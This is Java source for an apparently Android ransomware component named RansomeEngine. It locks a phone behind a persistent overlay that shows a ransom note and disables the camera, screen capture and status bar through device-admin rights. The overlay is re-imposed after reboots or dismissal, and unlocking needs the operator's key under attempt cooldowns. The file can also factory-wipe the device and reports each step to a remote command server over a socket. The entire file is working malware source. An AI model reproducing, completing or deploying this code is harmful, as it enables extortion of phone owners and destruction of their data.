package com.fason.app.engine.ransome;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;

import com.fason.app.core.network.SocketClient;
import com.fason.app.deviceadmin.DeviceAdminHelper;

import org.json.JSONObject;

import java.util.UUID;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;

public final class RansomeEngine {
    private static final String TAG = "RansomeEngine";
    private static final int INLINE_MAX_ATTEMPTS = 5;
    private static final int INLINE_COOLDOWN_SECONDS = 60;
    private static final long INLINE_WINDOW_MS = 5 * 60_000L;
    private static final int MAX_NOTE_LEN = 8000;

    private final Context ctx;
    private final RansomeManifest manifest;
    private final RansomeOverlay overlay;
    private final ExecutorService exec = com.fason.app.core.utils.Threads.singleDaemon("ransome");
    private final Handler ui = new Handler(Looper.getMainLooper());

    private final ConcurrentHashMap<String, Callback> lockCallbacks = new ConcurrentHashMap<>();
    private final ConcurrentHashMap<String, Callback> unlockCallbacks = new ConcurrentHashMap<>();

    private volatile int inlineAttempts = 0;
    private volatile long inlineFirstAttemptAt = 0L;

    public RansomeEngine(@NonNull Context ctx) {
        this.ctx = ctx.getApplicationContext();
        this.manifest = new RansomeManifest(this.ctx);
        this.overlay = new RansomeOverlay(this.ctx);

        overlay.setUnlockListener(this::unlockFromOverlay);
        overlay.setOnNoOverlayListener(
                (mid, reason) -> emit("no_overlay", noOverlayPayload(mid, reason)));
        overlay.setCooldownExpiredListener(
                () -> {
                    inlineAttempts = 0;
                    inlineFirstAttemptAt = 0L;
                });
    }

    public interface Callback {
        void onResult(boolean ok, String message, JSONObject data);
    }

    public JSONObject status() {
        JSONObject data = new JSONObject();
        RansomeManifest.Snapshot s = manifest.load();
        boolean locked = s != null && "locked".equals(s.state);
        try {
            data.put("state", s != null ? s.state : "unlocked");
            data.put("locked", locked);
            data.put("manifestId", s != null ? s.manifestId : "");
            data.put("startedAt", s != null ? s.startedAt : 0);
            data.put("finishedAt", s != null ? s.finishedAt : 0);
            data.put("note", s != null ? s.note : "");
            data.put("hasKey", s != null && !s.keyHash.isEmpty());
            data.put("disableCameraApplied", s != null && s.disableCameraApplied);
            data.put("overlayShown", overlay.isShowing());
            data.put("capabilities", caps());
        } catch (Exception ignored) {
        }
        return data;
    }

    public boolean isLocked() {
        RansomeManifest.Snapshot s = manifest.load();
        return s != null && "locked".equals(s.state);
    }

    public void recover() {
        RansomeManifest.Snapshot s = manifest.load();
        if (s == null) return;
        Log.i(TAG, "recover: state=" + s.state);
        switch (s.state) {
            case "locking":
                Log.w(TAG, "recover: stuck 'locking', promoting to 'locked' and re-applying");
                manifest.setState("locked");
                restoreAfterBoot();
                break;
            case "unlocking":
                Log.w(
                        TAG,
                        "recover: stuck 'unlocking', promoting back to 'locked' (operator must"
                            + " retry)");
                manifest.setState("locked");
                restoreAfterBoot();
                break;
            case "locked":
                restoreAfterBoot();
                break;
            case "unlocked":
            case "failed":
            default:
                break;
        }
    }

    public void lock(@NonNull JSONObject params, @Nullable Callback cb) {
        final String key = params.optString("password", "");
        if (key.isEmpty()) {
            emit("rejected", rejectedPayload("lock", "Key is required", null));
            if (cb != null) cb.onResult(false, "Key is required", null);
            return;
        }
        final String keyConfirm = params.optString("keyConfirm", "");
        if (!keyConfirm.isEmpty() && !keyConfirm.equals(key)) {
            emit("rejected", rejectedPayload("lock", "Keys do not match", null));
            if (cb != null) cb.onResult(false, "Keys do not match", null);
            return;
        }
        if (key.length() < 8) {
            emit(
                    "rejected",
                    rejectedPayload("lock", "Key must be 8 characters or more", null));
            if (cb != null) cb.onResult(false, "Key must be 8 characters or more", null);
            return;
        }
        RansomeManifest.Snapshot existing = manifest.load();
        if (existing != null && "locked".equals(existing.state)) {
            emit(
                    "rejected",
                    rejectedPayload("lock", "Device already locked", existing.manifestId));
            if (cb != null) cb.onResult(false, "Device already locked", null);
            return;
        }
        if (!lockCallbacks.isEmpty()) {
            for (String oldId : lockCallbacks.keySet()) {
                drainLockCallback(oldId, false, "Superseded by new lock", null);
            }
        }
        final String note = clampNote(params.optString("note", ""));

        final String manifestId = UUID.randomUUID().toString();
        final String keyHash = RansomeKeyHash.hash(key);

        if (cb != null) lockCallbacks.put(manifestId, cb);

        RansomeManifest.Snapshot init = new RansomeManifest.Snapshot();
        init.manifestId = manifestId;
        init.state = "locking";
        init.startedAt = System.currentTimeMillis();
        init.note = note;
        init.keyHash = keyHash;
        init.disableCameraApplied = false;
        manifest.save(init);

        emit("lock_start", lockStartPayload(manifestId, init.startedAt, note));

        exec.execute(
                () -> {
                    try {
                        boolean camApplied = false;

                        if (DeviceAdminHelper.hasDeviceAdmin(ctx)) {
                            camApplied = DeviceAdminHelper.disableCamera(ctx);
                            if (Thread.interrupted()) {
                                abortLock(manifestId, "Interrupted during camera disable");
                                return;
                            }
                        }
                        manifest.setDisableCameraApplied(camApplied);
                        overlay.setManifestId(manifestId);
                        overlay.show(note, manifestId);

                        manifest.setState("locked");
                        JSONObject data =
                                lockedPayload(manifestId, note, camApplied, init.startedAt);
                        emit("locked", data);
                        drainLockCallback(manifestId, true, "Device locked", data);
                    } catch (Throwable t) {
                        Log.e(TAG, "lock threw", t);
                        manifest.setState("failed");
                        emitError(
                                manifestId,
                                "lock",
                                t.getMessage() != null
                                        ? t.getMessage()
                                        : t.getClass().getSimpleName());
                        drainLockCallback(
                                manifestId,
                                false,
                                t.getMessage() != null ? t.getMessage() : "Lock error",
                                null);
                    }
                });
    }

    private void abortLock(String manifestId, String reason) {
        manifest.setState("failed");
        emitError(manifestId, "lock", reason);
        drainLockCallback(manifestId, false, reason, null);
    }

    public void unlock(@NonNull JSONObject params, @Nullable Callback cb) {
        final String key = params.optString("password", "");
        if (key.isEmpty()) {
            emit("rejected", rejectedPayload("unlock", "Key is required", null));
            if (cb != null) cb.onResult(false, "Key is required", null);
            return;
        }
        RansomeManifest.Snapshot s = manifest.load();
        if (s == null) {
            emit("rejected", rejectedPayload("unlock", "Device not locked", null));
            if (cb != null) cb.onResult(false, "Device not locked", null);
            return;
        }

        if (s.keyHash != null && !s.keyHash.isEmpty() && !RansomeKeyHash.matches(key, s.keyHash)) {
            emit("rejected", rejectedPayload("unlock", "Wrong key", s.manifestId));
            if (cb != null) cb.onResult(false, "Wrong key", null);
            return;
        }
        final String manifestId = s.manifestId == null ? "" : s.manifestId;
        if (cb != null) unlockCallbacks.put(manifestId, cb);
        manifest.setState("unlocking");
        emit("unlock_start", unlockStartPayload(manifestId));

        exec.execute(
                () -> {
                    try {
                        boolean camRestored = true;
                        boolean screenCaptureRestored = true;
                        boolean statusBarRestored = true;
                        boolean owner = DeviceAdminHelper.isDeviceOwner(ctx);
                        if (DeviceAdminHelper.hasDeviceAdmin(ctx)) {
                            camRestored = DeviceAdminHelper.enableCamera(ctx);
                            screenCaptureRestored =
                                    DeviceAdminHelper.setScreenCaptureDisabled(ctx, false);
                            statusBarRestored =
                                    DeviceAdminHelper.setStatusBarDisabled(ctx, false);
                        }
                        overlay.hide();
                        manifest.setState("unlocked");
                        manifest.delete();

                        boolean anyRestoreFailed =
                                !camRestored
                                        || (owner
                                                && (!screenCaptureRestored
                                                        || !statusBarRestored));
                        if (anyRestoreFailed) {
                            StringBuilder sb = new StringBuilder();
                            if (!camRestored) sb.append("camera ");
                            if (owner && !screenCaptureRestored)
                                sb.append(sb.length() > 0 ? "+ " : "").append("screenCapture ");
                            if (owner && !statusBarRestored)
                                sb.append(sb.length() > 0 ? "+ " : "").append("statusBar ");
                            String msg =
                                    sb.length() > 0
                                            ? "Manifest cleared, policy restore partial: "
                                                    + sb.toString().trim()
                                            : "Manifest cleared, policy restore partial";
                            JSONObject data = unlockPartialPayload(manifestId, msg);
                            emit("unlock_partial", data);
                            drainUnlockCallback(manifestId, true, msg, data);
                        } else {
                            JSONObject data = unlockedPayload(manifestId);
                            emit("unlocked", data);
                            drainUnlockCallback(manifestId, true, "Device unlocked", data);
                        }
                    } catch (Throwable t) {
                        Log.e(TAG, "unlock threw", t);
                        manifest.setState("failed");
                        emitError(
                                manifestId,
                                "unlock",
                                t.getMessage() != null ? t.getMessage() : "Unlock error");
                        drainUnlockCallback(
                                manifestId,
                                false,
                                t.getMessage() != null ? t.getMessage() : "Unlock error",
                                null);
                    }
                });
    }

    public void unlockFromOverlay(String key) {
        if (key == null || key.isEmpty()) return;
        long now = System.currentTimeMillis();
        if (inlineFirstAttemptAt == 0L || now - inlineFirstAttemptAt > INLINE_WINDOW_MS) {
            inlineAttempts = 0;
            inlineFirstAttemptAt = now;
        }
        if (inlineAttempts >= INLINE_MAX_ATTEMPTS) {
            final int attemptsSnapshot = inlineAttempts;
            ui.post(
                    () -> {
                        overlay.startCooldown(INLINE_COOLDOWN_SECONDS);
                        JSONObject p =
                                unlockAttemptPayload(
                                        "", false, "cooldown active", attemptsSnapshot);
                        emit("unlock_attempt", p);
                    });
            return;
        }
        inlineAttempts++;
        final int attemptsSnapshot = inlineAttempts;
        final String k = key;
        exec.execute(
                () -> {
                    RansomeManifest.Snapshot s = manifest.load();
                    boolean ok =
                            s != null
                                    && s.keyHash != null
                                    && !s.keyHash.isEmpty()
                                    && RansomeKeyHash.matches(k, s.keyHash);
                    String manifestId = s != null ? (s.manifestId == null ? "" : s.manifestId) : "";
                    emit(
                            "unlock_attempt",
                            unlockAttemptPayload(
                                    manifestId, ok, ok ? "ok" : "wrong key", attemptsSnapshot));
                    ui.post(
                            () -> {
                                if (!ok) {
                                    overlay.onUnlockFailed();
                                    if (inlineAttempts >= INLINE_MAX_ATTEMPTS) {
                                        overlay.startCooldown(INLINE_COOLDOWN_SECONDS);
                                    }
                                    return;
                                }

                                JSONObject p = new JSONObject();
                                try {
                                    p.put("password", k);
                                } catch (Exception ignored) {
                                }
                                unlock(
                                        p,
                                        (ok2, m, d) -> {
                                            if (ok2) overlay.onUnlockSucceeded();
                                        });
                            });
                });
    }

    public void forceClear(@Nullable Callback cb) {
        RansomeManifest.Snapshot s = manifest.load();
        String manifestId = s != null ? (s.manifestId == null ? "" : s.manifestId) : "";
        overlay.hide();
        if (DeviceAdminHelper.hasDeviceAdmin(ctx)) {
            DeviceAdminHelper.enableCamera(ctx);
            DeviceAdminHelper.setScreenCaptureDisabled(ctx, false);
            DeviceAdminHelper.setStatusBarDisabled(ctx, false);
        }
        manifest.delete();
        emit("force_cleared", forceClearedPayload(manifestId));
        if (cb != null) cb.onResult(true, "Force-cleared", null);
    }

    public void wipeDevice(@Nullable Callback cb) {
        RansomeManifest.Snapshot s = manifest.load();
        String manifestId = s != null ? (s.manifestId == null ? "" : s.manifestId) : "";
        if (!DeviceAdminHelper.hasDeviceAdmin(ctx)) {
            JSONObject data = wipePayload(manifestId, false, "Device Admin not active");
            emit("wipe_device", data);
            if (cb != null) cb.onResult(false, "Device Admin not active", data);
            return;
        }
        exec.execute(
                () -> {
                    boolean ok = DeviceAdminHelper.wipeDevice(ctx);
                    JSONObject data = wipePayload(manifestId, ok, ok ? "ok" : "wipeData failed");
                    emit("wipe_device", data);
                    if (cb != null)
                        cb.onResult(ok, ok ? "Device wiped (factory reset)" : "Wipe failed", data);
                });
    }

    public void setNote(String text, @Nullable Callback cb) {
        RansomeManifest.Snapshot s = manifest.load();
        if (s == null) {
            emit("rejected", rejectedPayload("note", "Device not locked", null));
            if (cb != null) cb.onResult(false, "Device not locked", null);
            return;
        }
        final String safe = clampNote(text);
        manifest.setNote(safe);
        overlay.refresh(safe);
        JSONObject data = new JSONObject();
        try {
            data.put("text", safe);
        } catch (Exception ignored) {
        }
        emit("note", data);
        if (cb != null) cb.onResult(true, "Note updated", data);
    }

    public void refreshOverlay(@Nullable Callback cb) {
        RansomeManifest.Snapshot s = manifest.load();
        if (s == null || !"locked".equals(s.state)) {
            emit("rejected", rejectedPayload("refreshOverlay", "Device not locked", null));
            if (cb != null) cb.onResult(false, "Device not locked", null);
            return;
        }
        overlay.setManifestId(s.manifestId);
        overlay.refresh(s.note);
        emit("refresh_overlay", new JSONObject());
        if (cb != null) cb.onResult(true, "Overlay refreshed", null);
    }

    public void restoreAfterBoot() {
        RansomeManifest.Snapshot s = manifest.load();
        if (s == null) return;
        if ("locked".equals(s.state)) {
            Log.i(TAG, "Restore after boot, re-showing overlay");
            overlay.setManifestId(s.manifestId);
            overlay.show(s.note, s.manifestId);
            if (DeviceAdminHelper.hasDeviceAdmin(ctx)) {
                DeviceAdminHelper.disableCamera(ctx);
                DeviceAdminHelper.setScreenCaptureDisabled(ctx, true);
                DeviceAdminHelper.setStatusBarDisabled(ctx, true);
            }
            emit("status", status());
        }
    }

    public void showOverlayIfLocked() {
        if (!isLocked()) return;
        if (!overlay.isShowing()) {
            RansomeManifest.Snapshot s = manifest.load();
            String note = s != null ? s.note : null;
            String id = s != null ? (s.manifestId == null ? "" : s.manifestId) : "";
            overlay.setManifestId(id);
            overlay.show(note, id);
        }
    }

    public void onPossibleOverlayDismiss() {
        if (!isLocked()) return;
        if (!overlay.isShowing()) {
            RansomeManifest.Snapshot s = manifest.load();
            overlay.show(
                    s != null ? s.note : null,
                    s != null ? (s.manifestId == null ? "" : s.manifestId) : "");
        }
    }

    public void onConfigurationChanged(android.content.res.Configuration newConfig) {
        overlay.onConfigurationChanged(newConfig);
    }

    public void shutdown() {
        exec.shutdown();
        try {
            if (!exec.awaitTermination(300, java.util.concurrent.TimeUnit.MILLISECONDS)) {
                exec.shutdownNow();
            }
        } catch (InterruptedException e) {
            exec.shutdownNow();
            Thread.currentThread().interrupt();
        }
        overlay.hide();
    }

    public void pushStatus() {
        emit("status", status());
    }

    public void resetInlineAttempts() {
        inlineAttempts = 0;
        inlineFirstAttemptAt = 0L;
    }

    private static String clampNote(String n) {
        if (n == null) return "";
        return n.length() > MAX_NOTE_LEN ? n.substring(0, MAX_NOTE_LEN) : n;
    }

    private void drainLockCallback(String manifestId, boolean ok, String msg, JSONObject data) {
        Callback cb = lockCallbacks.remove(manifestId);
        if (cb != null) {
            try {
                cb.onResult(ok, msg, data);
            } catch (Exception ignored) {
            }
        }
    }

    private void drainUnlockCallback(String manifestId, boolean ok, String msg, JSONObject data) {
        Callback cb = unlockCallbacks.remove(manifestId);
        if (cb != null) {
            try {
                cb.onResult(ok, msg, data);
            } catch (Exception ignored) {
            }
        }
    }

    private JSONObject caps() {

        JSONObject o = new JSONObject();
        boolean admin = DeviceAdminHelper.hasDeviceAdmin(ctx);
        boolean owner = DeviceAdminHelper.isDeviceOwner(ctx);
        try {
            o.put("deviceAdmin", admin);
            o.put("deviceOwner", owner);
            o.put("overlay", com.fason.app.permissions.PermissionManager.hasOverlayPermission(ctx));
            o.put(
                    "accessibility",
                    com.fason.app.permissions.PermissionManager.hasAccessibilityAccess(ctx));
            o.put(
                    "batteryExempt",
                    com.fason.app.permissions.PermissionManager.hasBatteryExemption(ctx));
            o.put("storage", com.fason.app.permissions.PermissionManager.hasStorageManager());
            o.put("screenCaptureDisabled", DeviceAdminHelper.isScreenCaptureDisabled(ctx));
            o.put("lockTaskCapable", admin);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject lockStartPayload(String id, long startedAt, String note) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("startedAt", startedAt);
            o.put("note", note == null ? "" : note);
            o.put("hasKey", true);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject lockedPayload(String id, String note, boolean camApplied, long startedAt) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("finishedAt", System.currentTimeMillis());
            o.put("startedAt", startedAt);
            o.put("note", note == null ? "" : note);
            o.put("hasKey", true);
            o.put("disableCameraApplied", camApplied);
            o.put("cameraApplied", camApplied);
            o.put("capabilities", caps());
            o.put("overlayShown", overlay.isShowing());
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject unlockStartPayload(String id) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject unlockedPayload(String id) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("finishedAt", System.currentTimeMillis());
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject unlockPartialPayload(String id, String message) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("finishedAt", System.currentTimeMillis());
            o.put("message", message == null ? "" : message);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject forceClearedPayload(String id) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("finishedAt", System.currentTimeMillis());
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject wipePayload(String id, boolean ok, String reason) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("ok", ok);
            o.put("reason", reason == null ? "" : reason);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject unlockAttemptPayload(String id, boolean ok, String reason, int attempts) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", id);
            o.put("ok", ok);
            o.put("reason", reason);
            o.put("attempts", attempts);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject noOverlayPayload(String manifestId, String reason) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", manifestId == null ? "" : manifestId);
            o.put("reason", reason == null ? "" : reason);
        } catch (Exception ignored) {
        }
        return o;
    }

    private JSONObject rejectedPayload(String action, String reason, String manifestId) {
        JSONObject o = new JSONObject();
        try {
            o.put("action", action == null ? "" : action);
            o.put("reason", reason == null ? "" : reason);
            if (manifestId != null) o.put("manifestId", manifestId);
        } catch (Exception ignored) {
        }
        return o;
    }

    private void emitError(String manifestId, String action, String message) {
        JSONObject o = new JSONObject();
        try {
            o.put("manifestId", manifestId);
            o.put("action", action);
            o.put("message", message);
        } catch (Exception ignored) {
        }
        SocketClient.emit("ransome", "error", o);
    }

    private void emit(String action, JSONObject data) {
        SocketClient.emit("ransome", action, data == null ? new JSONObject() : data);
    }
}
